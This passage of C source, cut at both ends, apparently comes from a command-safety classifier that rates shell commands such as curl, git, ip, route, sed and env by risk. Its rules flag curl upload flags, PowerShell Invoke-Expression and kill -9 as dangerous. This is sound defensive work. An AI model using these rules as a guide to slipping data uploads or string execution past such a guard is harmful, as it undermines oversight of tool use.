            const char *look = scan;
            if (next_token(&look, &ts, &tl) &&
                (tok_eq(ts, tl, "-v") || tok_eq(ts, tl, "-V"))) {
                return has_sudo && redir < CMD_WRITE ? CMD_WRITE : redir;
            }
        }

        for (;;) {
            const char *look = scan;
            if (!next_token(&look, &ts, &tl)) break;
            if (tok_is_obscured_flag(ts, tl)) {
                if (wlvl < CMD_UNKNOWN) wlvl = CMD_UNKNOWN;
                scan = look;
                continue;
            }
            if (tl >= 1 && ts[0] == '-' && !(need_duration && tl > 1 &&
                                              isdigit((unsigned char)ts[1]))) {
                int takes = 0;
                CmdSafetyLevel fl = CMD_READ;
                scan = look;
                if (tok_eq(ts, tl, "--")) break;
                if (!wrapper_flag(base1, base1_len, ts, tl, &takes, &fl)) {
                    if (fl < CMD_UNKNOWN) fl = CMD_UNKNOWN;
                }
                if (fl > wlvl) wlvl = fl;
                if (is_env && (tok_eq(ts, tl, "-S") || tok_prefix(ts, tl, "-S") ||
                               tok_eq(ts, tl, "--split-string") ||
                               tok_prefix(ts, tl, "--split-string="))) {
                    /* The value is itself a command line. */
                    char buf[1024];
                    const char *v = NULL; size_t vl = 0;
                    if (takes) {
                        if (next_token(&scan, &v, &vl)) tok_unquote(v, vl, buf, sizeof buf);
                        else buf[0] = '\0';
                        takes = 0;
                    } else {
                        const char *eq = memchr(ts, '=', tl);
                        const char *vs = eq ? eq + 1 : ts + 2;
                        tok_unquote(vs, (size_t)((ts + tl) - vs), buf, sizeof buf);
                    }
                    if (buf[0]) {
                        CmdSafetyLevel sl = classify_linux_segment(buf, strlen(buf), NULL, 0);
                        if (sl > wlvl) wlvl = sl;
                    }
                    if (wlvl < CMD_UNKNOWN) wlvl = CMD_UNKNOWN;
                }
                if (takes) {
                    const char *v; size_t vl;
                    (void)next_token(&scan, &v, &vl);
                }
                continue;
            }
            if (is_env) {
                size_t k = 0;
                while (k < tl && (isalnum((unsigned char)ts[k]) || ts[k] == '_')) k++;
                if (k > 0 && k < tl && ts[k] == '=') {
                    if (!env_var_is_benign(ts, k) && wlvl < CMD_WRITE)
                        wlvl = CMD_WRITE;
                    scan = look;
                    continue;
                }
            }
            if (need_duration) { /* timeout DURATION */
                need_duration = 0;
                scan = look;
                continue;
            }
            break;
        }

        const char *cmd_start = NULL;
        const char *cmd_end = NULL;
        while (next_token(&scan, &ts, &tl)) {
            if (!cmd_start) cmd_start = ts;
            cmd_end = ts + tl;
        }

        if (is_nohup && wlvl < CMD_WRITE) wlvl = CMD_WRITE;
        if (cmd_start) {
            CmdSafetyLevel sub = classify_linux_segment(cmd_start,
                                                          (size_t)(cmd_end - cmd_start),
                                                          NULL, 0);
            CmdSafetyLevel lvl = sub > wlvl ? sub : wlvl;
            if (has_sudo && lvl < CMD_WRITE) lvl = CMD_WRITE;
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "%.*s wraps: %.*s",
                         (int)base1_len, base1, (int)(cmd_end - cmd_start), cmd_start);
            return lvl;
        }
        if (wlvl > redir && reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "%.*s: option outside the known-safe set",
                     (int)base1_len, base1);
        if (wlvl > redir) return has_sudo && wlvl < CMD_WRITE ? CMD_WRITE : wlvl;
        /* Nothing left after the wrapper's own options/arguments: fall
         * through unclassified, keeping today's level for the bare
         * wrapper (env/printenv via linux_read_cmds below, everything
         * else via the final CMD_UNKNOWN fallback). */
    }

    if (tok_in_list(base1, base1_len, linux_critical_cmds)) {
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "critical command: %.*s",
                     (int)base1_len, base1);
        return CMD_CRITICAL;
    }

    if (tok_has_prefix(base1, base1_len, linux_critical_prefixes)) {
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "critical prefix: %.*s",
                     (int)base1_len, base1);
        return CMD_CRITICAL;
    }

    /* PowerShell's iex / Invoke-Expression executes a string as code --
     * CRITICAL as the command itself, not only as a pipe target. */
    if (tok_is_iex_or_invoke_expression(base1, base1_len)) {
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size,
                     "iex/Invoke-Expression: executes a string as code");
        return CMD_CRITICAL;
    }

    if (tok_eq(base1, base1_len, "kill")) {
        const char *scan = p;
        const char *ts;
        size_t tl;
        while (next_token(&scan, &ts, &tl)) {
            if (tok_in_list(ts, tl, kill_critical_flags)) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size, "kill with signal 9");
                return CMD_CRITICAL;
            }
        }
        CmdSafetyLevel level = CMD_WRITE;
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "kill (non-critical signal)");
        return level > redir ? level : redir;
    }

    if (is_db_cli(base1, base1_len)) {
        const char *db_why = "";
        CmdSafetyLevel db_level = scan_db_cli_args(base1, base1_len, p, seg_end, &db_why);
        if (has_sudo && db_level < CMD_WRITE) {
            db_level = CMD_WRITE;
            if (!db_why[0]) db_why = "sudo escalation";
        }
        if (db_level > redir) redir = db_level;
        if (reason_buf && reason_buf_size > 0 && db_level > CMD_READ)
            snprintf(reason_buf, reason_buf_size, "%s via %.*s", db_why,
                     (int)base1_len, base1);
        return redir;
    }

    /* Package-manager dry runs report and change nothing (spec 3.3). Checked
     * before the subcommand rules so that "apt-get purge --dry-run" is SAFE
     * rather than CRITICAL. "-s" is apt's short simulate flag only. */
    if (tok_in_list(base1, base1_len, pkg_mgr_cmds)) {
        const char *scan = p;
        const char *ts;
        size_t tl;
        int apt_family = tok_eq(base1, base1_len, "apt")
                      || tok_eq(base1, base1_len, "apt-get")
                      || tok_eq(base1, base1_len, "aptitude");
        while (next_token(&scan, &ts, &tl)) {
            if (tok_in_list(ts, tl, pkg_mgr_dry_run_flags)
                || (apt_family && tok_eq(ts, tl, "-s"))) {
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size,
                             "%.*s dry run: reports without changing anything",
                             (int)base1_len, base1);
                return redir;
            }
        }
    }

    /* terraform plan: changes no infrastructure, but it runs provider and
     * data-source code, so it is UNKNOWN rather than READ. Checked ahead
     * of linux_subcmd_rules, whose "terraform plan" row says READ. */
    if (tok_eq(base1, base1_len, "terraform")) {
        const char *p2 = p;
        const char *sub_s; size_t sub_l;
        if (next_token(&p2, &sub_s, &sub_l) && tok_eq(sub_s, sub_l, "plan")) {
            CmdSafetyLevel level = CMD_UNKNOWN;
            if (has_sudo && level < CMD_WRITE) level = CMD_WRITE;
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "terraform plan: can run arbitrary provider code");
            return level > redir ? level : redir;
        }
    }

    /* curl: every flag against an explicit allow-list. Evaluated before
     * linux_subcmd_rules below, whose "curl"+"-o"/"-O" rows do not know the
     * "-o /dev/null" / "-o -" exception. That exception holds only while
     * nothing else on the line writes output (a second -o, -O, -D to a
     * file, -w with %output{} or an @file format), uploads (-T, data or a
     * form), reads a
     * config (-K) or starts a second transfer (--next). -H/-b values that
     * name a local file ("@F", or a -b value without "=") are WRITE. */
    if (tok_eq(base1, base1_len, "curl")) {
        static const char *const safe_noval[] = {
            "--fail", "--fail-with-body", "--compressed", "--get", "--http1.0",
            "--http1.1", "--http2", "--http3", "--location", "--location-trusted",
            "--progress-bar", "--no-progress-meter", "--help", "--version",
            "--silent", "--show-error", "--insecure", "--head", "--include",
            "--verbose", "--ipv4", "--ipv6", "--retry-connrefused",
            "--retry-all-errors", "--globoff", "--no-buffer", "--disable",
            "--no-keepalive", "--tcp-nodelay", "--tlsv1.2", "--tlsv1.3",
            "--fail-early", "--path-as-is", "--show-headers", NULL
        };
        static const char *const safe_val[] = {
            "--user-agent", "--referer", "--max-time", "--connect-timeout",
            "--proxy", "--user", "--noproxy", "--resolve", "--cacert", "--capath",
            "--cert", "--key", "--max-redirs", "--range", "--continue-at", "--url",
            "--retry", "--retry-delay", "--retry-max-time", "--limit-rate",
            "--interface", "--connect-to", "--proxy-user", NULL
        };
        static const char *const write_prefix[] = {
            "--data", "--form", "--trace", NULL
        };
        static const char *const write_exact[] = {
            "--output-dir", "--create-dirs", "--upload-file", "--json",
            "--cookie-jar", "--libcurl", "--stderr", "--etag-save", "--hsts",
            "--alt-svc", "--remote-name", "--remote-name-all",
            "--remote-header-name", NULL
        };
        const char *scan = p;
        const char *ts;
        size_t tl;
        CmdSafetyLevel level = CMD_READ;
        int outputs = 0, null_outputs = 0, other_io = 0;
        char val[512];
        while (next_token(&scan, &ts, &tl)) {
            if (tok_is_obscured_flag(ts, tl)) {
                if (level < CMD_UNKNOWN) level = CMD_UNKNOWN;
                continue;
            }
            if (tok_has_active_expansion(ts, tl)) {
                if (level < CMD_UNKNOWN) level = CMD_UNKNOWN;
            }
            if (tl < 2 || ts[0] != '-') continue;      /* URL or other operand */
            if (ts[1] == '-') {
                size_t nlen = 0;
                while (nlen < tl && ts[nlen] != '=') nlen++;
                int has_eq = nlen < tl;
                char name[64];
                if (nlen >= sizeof name) { if (level < CMD_UNKNOWN) level = CMD_UNKNOWN; continue; }
                memcpy(name, ts, nlen);
                name[nlen] = '\0';
                int wants = tok_in_list(name, nlen, safe_val) ||
                            tok_eq(name, nlen, "--output") || tok_eq(name, nlen, "--dump-header") ||
                            tok_eq(name, nlen, "--request") || tok_eq(name, nlen, "--config") ||
                            tok_eq(name, nlen, "--header") || tok_eq(name, nlen, "--cookie") ||
                            tok_eq(name, nlen, "--write-out");
                val[0] = '\0';
                if (wants) {
                    const char *v; size_t vl;
                    if (has_eq) tok_unquote(ts + nlen + 1, tl - nlen - 1, val, sizeof val);
                    else if (next_token(&scan, &v, &vl)) tok_unquote(v, vl, val, sizeof val);
                }
                size_t vlen = strlen(val);
                if (tok_in_list(name, nlen, safe_noval) && !has_eq) continue;
                if (tok_in_list(name, nlen, safe_val)) continue;
                if (tok_in_list(name, nlen, write_exact) || tok_has_prefix(name, nlen, write_prefix)) {
                    level = CMD_WRITE;
                    other_io = 1;
                } else if (tok_eq(name, nlen, "--output")) {
                    outputs++;
                    if (curl_value_is_devnull_or_dash(val, vlen)) null_outputs++;
                    else level = CMD_WRITE;
                } else if (tok_eq(name, nlen, "--dump-header")) {
                    if (!curl_value_is_devnull_or_dash(val, vlen)) { level = CMD_WRITE; other_io = 1; }
                } else if (tok_eq(name, nlen, "--request")) {
                    if (!curl_method_is_safe(val, vlen)) level = CMD_WRITE;
                } else if (tok_eq(name, nlen, "--header")) {
                    if (val[0] == '@') level = CMD_WRITE;
                } else if (tok_eq(name, nlen, "--cookie")) {
                    if (val[0] == '@' || !strchr(val, '=')) level = CMD_WRITE;
                } else if (tok_eq(name, nlen, "--write-out")) {
                    if (strstr(val, "%output{")) { level = CMD_WRITE; other_io = 1; }
                    else if (val[0] == '@') {
                        other_io = 1;
                        if (level < CMD_UNKNOWN) level = CMD_UNKNOWN;
                    }
                } else {
                    /* --config, --next and everything not listed */
                    if (tok_eq(name, nlen, "--config") || tok_eq(name, nlen, "--next"))
                        other_io = 1;
                    if (level < CMD_UNKNOWN) level = CMD_UNKNOWN;
                }
                continue;
            }
            for (size_t i = 1; i < tl; i++) {
                char c = ts[i];
                if (strchr("sSLIivkf46G#hVqgN", c)) continue;
                if (c == 'O' || c == 'J') {
                    level = CMD_WRITE;
                    other_io = 1;
                    continue;
                }
                if (!strchr("oTdFcDXHbwAemxuErCUK", c)) {
                    if (c == ':') other_io = 1;                 /* -: is --next */
                    if (level < CMD_UNKNOWN) level = CMD_UNKNOWN;
                    break;
                }
                /* A value-taking letter: the rest of the word, or the next
                 * word. */
                val[0] = '\0';
                if (i + 1 < tl) {
                    tok_unquote(ts + i + 1, tl - i - 1, val, sizeof val);
                } else {
                    const char *v; size_t vl;
                    if (next_token(&scan, &v, &vl)) tok_unquote(v, vl, val, sizeof val);
                }
                size_t vlen = strlen(val);
                switch (c) {
                case 'o':
                    outputs++;
                    if (curl_value_is_devnull_or_dash(val, vlen)) null_outputs++;
                    else level = CMD_WRITE;
                    break;
                case 'T': case 'd': case 'F': case 'c':
                    level = CMD_WRITE;
                    other_io = 1;
                    break;
                case 'D':
                    if (!curl_value_is_devnull_or_dash(val, vlen)) { level = CMD_WRITE; other_io = 1; }
                    break;
                case 'X':
                    if (!curl_method_is_safe(val, vlen)) level = CMD_WRITE;
                    break;
                case 'H':
                    if (val[0] == '@') level = CMD_WRITE;
                    break;
                case 'b':
                    if (val[0] == '@' || !strchr(val, '=')) level = CMD_WRITE;
                    break;
                case 'w':
                    if (strstr(val, "%output{")) { level = CMD_WRITE; other_io = 1; }
                    else if (val[0] == '@') {
                        other_io = 1;
                        if (level < CMD_UNKNOWN) level = CMD_UNKNOWN;
                    }
                    break;
                case 'K':
                    other_io = 1;
                    if (level < CMD_UNKNOWN) level = CMD_UNKNOWN;
                    break;
                default:        /* A e m x u E r C U: values that stay local */
                    break;
                }
                break;
            }
        }
        if (null_outputs && (outputs > 1 || other_io) && level < CMD_WRITE)
            level = CMD_WRITE;
        if (has_sudo && level < CMD_WRITE) level = CMD_WRITE;
        if (reason_buf && reason_buf_size > 0 && level > CMD_READ)
            snprintf(reason_buf, reason_buf_size, "curl: flag outside the known-safe set");
        return level > redir ? level : redir;
    }

    /* git: global options against an allow-list (-c, --git-dir,
     * --work-tree, --exec-path and anything unlisted can point git at
     * another program, config or tree: UNKNOWN), then the subcommand. Only
     * log/show/diff/whatchanged, status, branch (listing), rev-parse,
     * ls-files, blame and a bare or -v "remote" can be READ, each with its
     * own flag allow-list; every other subcommand is WRITE. */
    if (tok_eq(base1, base1_len, "git")) {
        static const char *const git_safe_globals[] = {
            "--no-pager", "-P", "-p", "--paginate", "--no-optional-locks",
            "--literal-pathspecs", "--glob-pathspecs", "--noglob-pathspecs",
            "--icase-pathspecs", "--no-replace-objects", "--no-lazy-fetch",
            "--no-advice", "--version", "--help", NULL
        };
        static const char *const git_valued_globals[] = {
            "-c", "--git-dir", "--work-tree", "--namespace", "--config-env",
            "--super-prefix", NULL
        };
        const char *scan = p;
        const char *ts;
        size_t tl;
        const char *sub_s = NULL;
        size_t sub_l = 0;
        CmdSafetyLevel level = CMD_READ;
        while (next_token(&scan, &ts, &tl)) {
            if (tok_is_obscured_flag(ts, tl)) {
                if (level < CMD_UNKNOWN) level = CMD_UNKNOWN;
                continue;
            }
            if (ts[0] != '-') { sub_s = ts; sub_l = tl; break; }
            if (tok_eq(ts, tl, "-C")) {
                const char *v; size_t vl;
                (void)next_token(&scan, &v, &vl);
                continue;
            }
            if (tok_in_list(ts, tl, git_safe_globals)) continue;
            if (level < CMD_UNKNOWN) level = CMD_UNKNOWN;
            if (tok_in_list(ts, tl, git_valued_globals)) {
                const char *v; size_t vl;
                (void)next_token(&scan, &v, &vl);
            }
        }
        if (sub_s) {
            CmdSafetyLevel sl = CMD_READ;
            const FlagSpec *spec = NULL;
            if (tok_eq(sub_s, sub_l, "log") || tok_eq(sub_s, sub_l, "show") ||
                tok_eq(sub_s, sub_l, "diff") || tok_eq(sub_s, sub_l, "whatchanged"))
                spec = &git_log_spec;
            else if (tok_eq(sub_s, sub_l, "status"))
                spec = &git_status_spec;
            else if (tok_eq(sub_s, sub_l, "rev-parse"))
                spec = &git_rev_parse_spec;
            else if (tok_eq(sub_s, sub_l, "ls-files"))
                spec = &git_ls_files_spec;
            else if (tok_eq(sub_s, sub_l, "blame"))
                spec = &git_blame_spec;

            if (spec) {
                sl = flag_scan(spec, scan, NULL);
            } else if (tok_eq(sub_s, sub_l, "branch")) {
                /* Listing only while every operand is a pattern of a list
                 * mode; an operand anywhere else names a branch to create. */
                static const char *const list_mode_flags[] = {
                    "--list", "--contains", "--no-contains", "--merged",
                    "--no-merged", "--points-at", NULL
                };
                int list_mode = 0, operands = 0, only = 0;
                const char *s2 = scan;
                while (next_token(&s2, &ts, &tl)) {
                    size_t nlen = 0;
                    while (nlen < tl && ts[nlen] != '=') nlen++;
                    if (!only && (tok_eq(ts, tl, "-l") || tok_in_list(ts, nlen, list_mode_flags)))
                        list_mode = 1;
                    if (flag_word(&git_branch_spec, ts, tl, &s2, &sl, &only)) operands++;
                }
                if (operands && !list_mode && sl < CMD_WRITE) sl = CMD_WRITE;
            } else if (tok_eq(sub_s, sub_l, "remote")) {
                const char *s2 = scan;
                while (next_token(&s2, &ts, &tl)) {
                    if (tok_eq(ts, tl, "-v") || tok_eq(ts, tl, "--verbose")) continue;
                    sl = CMD_WRITE;
                    break;
                }
            } else {
                sl = CMD_WRITE;
            }
            if (sl > level) level = sl;
        }
        if (has_sudo && level < CMD_WRITE) level = CMD_WRITE;
        if (reason_buf && reason_buf_size > 0 && level > CMD_READ) {
            if (sub_s)
                snprintf(reason_buf, reason_buf_size,
                         level == CMD_WRITE ? "git %.*s: changes the repository or writes a file"
                                            : "git %.*s: option outside the known-safe set",
                         (int)sub_l, sub_s);
            else
                snprintf(reason_buf, reason_buf_size, "git: option outside the known-safe set");
        }
        return level > redir ? level : redir;
    }

    /* ip: READ only when the verb after the object is absent or exactly
     * show/list/lst/get/help. Any other verb -- including an abbreviation,
     * which ip accepts ("ip a d" is "ip addr delete") -- is WRITE; one that
     * abbreviates flush or delete, and "link set", are CRITICAL. Global
     * options are matched by prefix in iproute2's own order, value-taking
     * ones consume their value, -batch/-force and unknown ones are
     * UNKNOWN. */
    if (tok_eq(base1, base1_len, "ip")) {
        static const struct {
            const char *name;
            unsigned char exact, takes, unknown;
        } ip_globals[] = {
            { "-loops", 0, 1, 0 }, { "-family", 0, 1, 0 }, { "-4", 1, 0, 0 },
            { "-6", 1, 0, 0 }, { "-0", 1, 0, 0 }, { "-M", 1, 0, 0 }, { "-B", 1, 0, 0 },
            { "-human", 0, 0, 0 }, { "-human-readable", 0, 0, 0 }, { "-iec", 0, 0, 0 },
            { "-stats", 0, 0, 0 }, { "-statistics", 0, 0, 0 }, { "-details", 0, 0, 0 },
            { "-resolve", 0, 0, 0 }, { "-oneline", 0, 0, 0 }, { "-timestamp", 0, 0, 0 },
            { "-tshort", 0, 0, 0 }, { "-Version", 0, 0, 0 }, { "-force", 0, 0, 1 },
            { "-batch", 0, 1, 1 }, { "-brief", 0, 0, 0 }, { "-json", 0, 0, 0 },
            { "-pretty", 0, 0, 0 }, { "-rcvbuf", 0, 1, 0 }, { "-color", 0, 0, 0 },
            { "-help", 0, 0, 0 }, { "-netns", 0, 1, 0 }, { "-Numeric", 0, 0, 0 },
            { "-all", 0, 0, 0 }, { "-echo", 1, 0, 0 },
            { NULL, 0, 0, 0 }
        };
        const char *scan = p;
        const char *ts;
        size_t tl;
        CmdSafetyLevel level = CMD_READ;
        int all_ns = 0;
        const char *obj_s = NULL, *verb_s = NULL;
        size_t obj_l = 0, verb_l = 0;
        while (next_token(&scan, &ts, &tl)) {
            if (tok_is_obscured_flag(ts, tl)) {
                if (level < CMD_UNKNOWN) level = CMD_UNKNOWN;
                continue;
            }
            if (ts[0] != '-') { obj_s = ts; obj_l = tl; break; }
            if (tok_eq(ts, tl, "--")) {
                if (next_token(&scan, &ts, &tl)) { obj_s = ts; obj_l = tl; }
                break;
            }
            const char *o = ts;
            size_t ol = tl;
            if (ol > 2 && o[1] == '-') { o++; ol--; }        /* "--json" */
            size_t nl = 0;
            while (nl < ol && o[nl] != '=') nl++;              /* "-color=always" */
            int found = -1;
            for (int i = 0; ip_globals[i].name; i++) {
                size_t gl = strlen(ip_globals[i].name);
                if (ip_globals[i].exact ? (nl == gl && memcmp(o, ip_globals[i].name, gl) == 0)
                                        : (nl <= gl && memcmp(o, ip_globals[i].name, nl) == 0)) {
                    found = i;
                    break;
                }
            }
            if (found < 0 || (nl < ol && strcmp(ip_globals[found].name, "-color") != 0)) {
                if (level < CMD_UNKNOWN) level = CMD_UNKNOWN;
                continue;
            }
            if (ip_globals[found].unknown && level < CMD_UNKNOWN) level = CMD_UNKNOWN;
            if (strcmp(ip_globals[found].name, "-all") == 0) all_ns = 1;
            if (ip_globals[found].takes) {
                const char *v; size_t vl;
                (void)next_token(&scan, &v, &vl);
            }
        }
        if (obj_s && next_token(&scan, &ts, &tl)) { verb_s = ts; verb_l = tl; }
        /* Objects with a second level ("ip xfrm state list", "ip mptcp
         * endpoint show"): the verb follows the sub-object. */
        if (verb_s && (tok_eq(obj_s, obj_l, "xfrm") || tok_eq(obj_s, obj_l, "mptcp") ||
                       tok_eq(obj_s, obj_l, "ioam") || tok_eq(obj_s, obj_l, "sr"))) {
            verb_s = NULL;
            verb_l = 0;
            if (next_token(&scan, &ts, &tl)) { verb_s = ts; verb_l = tl; }
        }

        /* "ip netns exec" / "ip vrf exec", by any unambiguous prefix ip
         * itself would accept ("ip netn e", "ip n e", "ip vrf e"): the
         * object matches when the token is a prefix of the full name and
         * the verb matches when it is a prefix of "exec". */
        if (obj_s && verb_s &&
            ((obj_l >= 1 && obj_l <= 5 && memcmp(obj_s, "netns", obj_l) == 0) ||
             (obj_l >= 1 && obj_l <= 3 && memcmp(obj_s, "vrf", obj_l) == 0)) &&
            verb_l >= 1 && verb_l <= 4 && memcmp(verb_s, "exec", verb_l) == 0) {
            int is_netns = (obj_l <= 5 && memcmp(obj_s, "netns", obj_l) == 0);
            /* ip [-all] netns exec [NAME] CMD... / ip vrf exec NAME CMD...
             * -- classify what runs inside the namespace/VRF recursively,
             * and never counted for less than WRITE regardless of what
             * that turns out to be: this always changes what's reachable
             * from this shell, even when the inner command only reads. */
            const char *name_s; size_t name_l;
            if ((is_netns && all_ns) || next_token(&scan, &name_s, &name_l)) {
                const char *cmd_start = NULL, *cmd_end = NULL;
                while (next_token(&scan, &ts, &tl)) {
                    if (!cmd_start) cmd_start = ts;
                    cmd_end = ts + tl;
                }
                CmdSafetyLevel sub = CMD_WRITE;
                if (cmd_start && cmd_end > cmd_start) {
                    CmdSafetyLevel inner = classify_linux_segment(cmd_start,
                                             (size_t)(cmd_end - cmd_start), NULL, 0);
                    if (inner > sub) sub = inner;
                }
                if (sub > level) level = sub;
                if (has_sudo && level < CMD_WRITE) level = CMD_WRITE;
                if (reason_buf && reason_buf_size > 0)
                    snprintf(reason_buf, reason_buf_size,
                             is_netns ? "ip netns exec: runs a command in another namespace"
                                      : "ip vrf exec: runs a command in another VRF");
                return level > redir ? level : redir;
            }
        }

        /* An object ip does not know ("/ip firewall ..." is RouterOS, not
         * iproute2) makes ip exit with an error: UNKNOWN, not a verb rule. */
        if (obj_s) {
            static const char *const ip_objects[] = {
                "address", "addrlabel", "maddress", "route", "rule", "neighbor",
                "neighbour", "ntable", "ntbl", "link", "l2tp", "fou", "ila",
                "macsec", "tunnel", "tunl", "tuntap", "tap", "token", "tcpmetrics",
                "tcp_metrics", "monitor", "xfrm", "mroute", "mrule", "netns",
                "netconf", "vrf", "sr", "nexthop", "mptcp", "ioam", "stats",
                "help", NULL
            };
            int known = 0;
            for (int i = 0; ip_objects[i]; i++)
                if (obj_l <= strlen(ip_objects[i]) &&
                    memcmp(obj_s, ip_objects[i], obj_l) == 0) { known = 1; break; }
            if (!known) {
                if (level < CMD_UNKNOWN) level = CMD_UNKNOWN;
                verb_s = NULL;
            }
        }

        if (verb_s && !(tok_eq(verb_s, verb_l, "show") || tok_eq(verb_s, verb_l, "list") ||
                        tok_eq(verb_s, verb_l, "lst") || tok_eq(verb_s, verb_l, "get") ||
                        tok_eq(verb_s, verb_l, "help"))) {
            CmdSafetyLevel vl = CMD_WRITE;
            if ((verb_l <= 5 && memcmp(verb_s, "flush", verb_l) == 0) ||
                (verb_l <= 6 && memcmp(verb_s, "delete", verb_l) == 0) ||
                (obj_l <= 4 && memcmp(obj_s, "link", obj_l) == 0 &&
                 verb_l <= 3 && memcmp(verb_s, "set", verb_l) == 0))
                vl = CMD_CRITICAL;
            if (vl > level) level = vl;
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "ip %.*s %.*s: changes network state",
                         (int)obj_l, obj_s, (int)verb_l, verb_s);
        }
        if (has_sudo && level < CMD_WRITE) level = CMD_WRITE;
        if (level == CMD_UNKNOWN && reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "ip: option outside the known-safe set");
        if (level == CMD_CRITICAL) return level;
        return level > redir ? level : redir;
    }

    /* route: READ with the display options only. An operand is a change
     * (add, ...); del/delete/flush drop routes and are CRITICAL. */
    if (tok_eq(base1, base1_len, "route")) {
        const char *scan = p;
        const char *ts;
        size_t tl;
        CmdSafetyLevel level = CMD_READ;
        int only = 0;
        while (next_token(&scan, &ts, &tl)) {
            if (!flag_word(&route_spec, ts, tl, &scan, &level, &only)) continue;
            if (tok_eq(ts, tl, "del") || tok_eq(ts, tl, "delete") || tok_eq(ts, tl, "flush"))
                level = CMD_CRITICAL;
            else if (level < CMD_WRITE)
                level = CMD_WRITE;
            break;
        }
        if (has_sudo && level < CMD_WRITE) level = CMD_WRITE;
        if (reason_buf && reason_buf_size > 0 && level > CMD_READ)
            snprintf(reason_buf, reason_buf_size, "route: changes the routing table");
        if (level == CMD_CRITICAL) return level;
        return level > redir ? level : redir;
    }

    /* Three-token rules */
    {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len)) {
            const char *p3 = p2;
            if (next_token(&p3, &tok3_start, &tok3_len)) {
                for (int i = 0; linux_3token_rules[i].cmd; i++) {
                    const ThreeTokenRule *r = &linux_3token_rules[i];
                    if (tok_eq(base1, base1_len, r->cmd) &&
                        tok_eq(tok2_start, tok2_len, r->sub1) &&
                        tok_eq(tok3_start, tok3_len, r->sub2)) {
                        CmdSafetyLevel level = r->level;
                        if (has_sudo && level < CMD_CRITICAL) level = CMD_WRITE;
                        if (reason_buf && reason_buf_size > 0)
                            snprintf(reason_buf, reason_buf_size, "%s %s %s",
                                     r->cmd, r->sub1, r->sub2);
                        return level > redir ? level : redir;
                    }
                }
            }
        }
    }

    /* Two-token subcommand rules */
    {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len)) {
            for (int i = 0; linux_subcmd_rules[i].cmd; i++) {
                const SubcmdRule *r = &linux_subcmd_rules[i];
                if (tok_eq(base1, base1_len, r->cmd) &&
                    tok_eq(tok2_start, tok2_len, r->subcmd)) {
                    CmdSafetyLevel level = r->level;
                    if (has_sudo && level < CMD_CRITICAL) level = CMD_WRITE;
                    if (reason_buf && reason_buf_size > 0)
                        snprintf(reason_buf, reason_buf_size, "%s %s",
                                 r->cmd, r->subcmd);
                    return level > redir ? level : redir;
                }
            }
        }
    }

    /* rpm -q* / pacman -Q*: any query subcommand is read-only (spec 3.3
     * writes these as "-q*" / "-Q*" -- the exact -qa/-qi/-ql and
     * -Q/-Qs/-Qi rows above in linux_subcmd_rules only cover the common
     * forms; this prefix check catches the rest, e.g. "-qf", "-Qo"). Must
     * run before the linux_write_cmds check below, since both "rpm" and
     * "pacman" are flat WRITE by default. */
    if (tok_eq(base1, base1_len, "rpm")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            tok_prefix(tok2_start, tok2_len, "-q")) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "rpm -q*: query, read-only");
            return redir;
        }
    }
    if (tok_eq(base1, base1_len, "pacman")) {
        const char *p2 = p;
        if (next_token(&p2, &tok2_start, &tok2_len) &&
            tok_prefix(tok2_start, tok2_len, "-Q")) {
            if (reason_buf && reason_buf_size > 0)
                snprintf(reason_buf, reason_buf_size, "pacman -Q*: query, read-only");
            return redir;
        }
    }

    if (tok_in_list(base1, base1_len, linux_write_cmds)) {
        CmdSafetyLevel level = CMD_WRITE;
        if (reason_buf && reason_buf_size > 0)
            snprintf(reason_buf, reason_buf_size, "write command: %.*s",
                     (int)base1_len, base1);
        return level > redir ? level : redir;
    }

    if (tok_eq(base1, base1_len, "sed")) {
        /* Word by word with shell quoting, so a quoted script is one word:
         * -e/--expression values are scripts; otherwise the first operand
         * is the script and the rest are input files (never parsed as
         * script, so a file named "error.log" is not an e command). */
        const char *scan = p;
        char w[1024];
        int trunc = 0;
        const char *rs, *re;
        CmdSafetyLevel level = CMD_READ;
        int script_seen = 0, expect_script = 0, expect_value = 0, operands_only = 0;
        while (next_shell_word(&scan, seg_end, w, sizeof w, &trunc, &rs, &re)) {
            size_t wl = strlen(w);
            CmdSafetyLevel wlv = CMD_READ;
            if (trunc && level < CMD_UNKNOWN) level = CMD_UNKNOWN;
            if (!operands_only && tok_has_active_expansion(rs, (size_t)(re - rs))) {
                if (level < CMD_UNKNOWN) level = CMD_UNKNOWN;
            }
            if (expect_script) {
                wlv = sed_script_level(w);
                expect_script = 0;
            } else if (expect_value) {
                expect_value = 0;
            } else if (!operands_only && wl >= 2 && w[0] == '-' && w[1] == '-') {
                if (wl == 2) operands_only = 1;
                else if (tok_prefix(w, wl, "--expression=")) {
                    wlv = sed_script_level(w + 13);
                    script_seen = 1;
                } else if (tok_eq(w, wl, "--expression")) {
                    expect_script = 1;
                    script_seen = 1;
                } else if (tok_prefix(w, wl, "--in-place")) {
                    wlv = CMD_WRITE;
                } else if (tok_prefix(w, wl, "--file")) {
                    wlv = CMD_UNKNOWN;
                    script_seen = 1;
                    if (tok_eq(w, wl, "--file")) expect_value = 1;
                } else if (tok_eq(w, wl, "--line-length")) {
                    expect_value = 1;
                } else if (!tok_prefix(w, wl, "--line-length=") &&
                           !sed_is_safe_long_flag(w, wl)) {
                    wlv = CMD_UNKNOWN;
                }
            } else if (!operands_only && wl >= 2 && w[0] == '-') {
                for (size_t i = 1; i < wl; i++) {
                    char c = w[i];
                    if (c == 'i') { wlv = CMD_WRITE; break; } /* rest: suffix */
                    if (c == 'e') {
                        script_seen = 1;
